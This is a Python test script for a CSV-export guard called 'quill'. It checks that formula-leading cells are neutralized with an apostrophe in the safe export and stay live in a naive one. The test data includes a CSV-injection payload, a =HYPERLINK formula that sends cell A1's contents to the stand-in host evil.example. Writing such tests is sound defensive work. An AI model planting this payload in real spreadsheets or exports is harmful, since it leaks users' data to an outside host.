#!/usr/bin/env python3
"""Two-way proof for quill: a formula-trigger cell stays a live formula in a
naive CSV export and is neutralized in the safe one; benign cells are unchanged
and the CSV still parses back correctly."""
import csv
import importlib.util
import io
import os
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
spec = importlib.util.spec_from_file_location("quill", os.path.join(HERE, "..", "..", "src", "appsec_gates", "guards", "quill.py"))
q = importlib.util.module_from_spec(spec)
spec.loader.exec_module(q)

passed = failed = 0


def check(name, cond, detail=""):
    global passed, failed
    if cond:
        print(f"  PASS: {name}"); passed += 1
    else:
        print(f"  FAIL: {name} {detail}"); failed += 1


def field(csv_text, row_idx, col_idx):
    return list(csv.reader(io.StringIO(csv_text)))[row_idx][col_idx]


def main():
    payload = '=HYPERLINK("http://evil.example?c="&A1,"click")'
    rows = [["name", "note"], ["alice", payload], ["bob", "+1-555-0100"], ["carol", "@handle"]]

    # 1) The attack is real: the naive export keeps a live formula cell.
    buf_u = io.StringIO()
    q.write_csv_unsafe(rows, buf_u)
    check("the attack is real: naive CSV keeps a cell starting with '=' (a formula)",
          field(buf_u.getvalue(), 1, 1).startswith("="))

    # 2) The safe export neutralizes every formula-trigger cell.
    safe_text = q.to_string_safe(rows)
    check("safe CSV neutralizes the =HYPERLINK cell (now starts with ')",
          field(safe_text, 1, 1).startswith("'="))
    check("safe CSV neutralizes a '+'-leading cell", field(safe_text, 2, 1).startswith("'+"))
    check("safe CSV neutralizes a '@'-leading cell", field(safe_text, 3, 1).startswith("'@"))

    # 3) No safe cell begins with a bare formula trigger.
    reader = list(csv.reader(io.StringIO(safe_text)))
    all_cells = [c for row in reader for c in row]
    check("no cell in the safe CSV starts with a bare formula trigger",
          not any(c[:1] in ("=", "+", "-", "@") for c in all_cells))

    # 4) Benign cells are unchanged and the data still parses back.
    check("benign text cells are unchanged", field(safe_text, 1, 0) == "alice")
    check("safe CSV parses back to the right number of rows", len(reader) == len(rows))

    print()
    print("=" * 46)
    print(f" quill csv injection: {passed} passed, {failed} failed")
    print("=" * 46)
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
